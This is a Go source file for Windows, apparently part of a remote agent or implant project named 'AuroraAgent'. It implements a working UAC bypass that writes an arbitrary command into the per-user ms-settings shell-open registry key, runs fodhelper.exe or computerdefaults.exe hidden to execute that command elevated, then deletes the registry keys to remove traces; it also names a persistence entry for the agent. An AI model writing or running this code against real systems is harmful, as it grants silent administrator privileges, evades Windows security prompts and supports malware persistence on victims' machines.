//go:build windows

package win

import (
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"golang.org/x/sys/windows/registry"
)

const uacRegBase = `Software\Classes\ms-settings\Shell\Open\command`

// UACBypass launches command elevated through an auto-elevating Windows
// binary (fodhelper or computerdefaults) by hijacking its ms-settings
// shell-open command under HKCU.
func UACBypass(method, command string) error {
	method = strings.ToLower(strings.TrimSpace(method))
	if method == "" {
		method = "fodhelper"
	}
	if strings.TrimSpace(command) == "" {
		return errors.New("command is required")
	}
	var exe string
	sysRoot := os.Getenv("SystemRoot")
	if sysRoot == "" {
		sysRoot = `C:\Windows`
	}
	switch method {
	case "fodhelper":
		exe = filepath.Join(sysRoot, "System32", "fodhelper.exe")
	case "computerdefaults":
		exe = filepath.Join(sysRoot, "System32", "computerdefaults.exe")
	default:
		return fmt.Errorf("unsupported UAC method %q", method)
	}

	k, _, err := registry.CreateKey(registry.CURRENT_USER, uacRegBase, registry.SET_VALUE)
	if err != nil {
		return err
	}
	if err := k.SetStringValue("", command); err != nil {
		_ = k.Close()
		return err
	}
	if err := k.SetStringValue("DelegateExecute", ""); err != nil {
		_ = k.Close()
		return err
	}
	_ = k.Close()

	cmd := hiddenCommand(exe)
	startErr := cmd.Start()
	time.Sleep(2 * time.Second)
	cleanupUACKey()
	return startErr
}

func cleanupUACKey() {
	// Delete leaf first; ignore keys that do not exist.
	for _, path := range []string{
		uacRegBase,
		`Software\Classes\ms-settings\Shell\Open`,
		`Software\Classes\ms-settings\Shell`,
		`Software\Classes\ms-settings`,
	} {
		_ = registry.DeleteKey(registry.CURRENT_USER, path)
	}
}

// PersistName computes the default persistence value name for an agent.
func PersistName(base string) string {
	base = strings.TrimSpace(base)
	if base == "" {
		base = "AuroraAgent"
	}
	return SafeName(base)
}
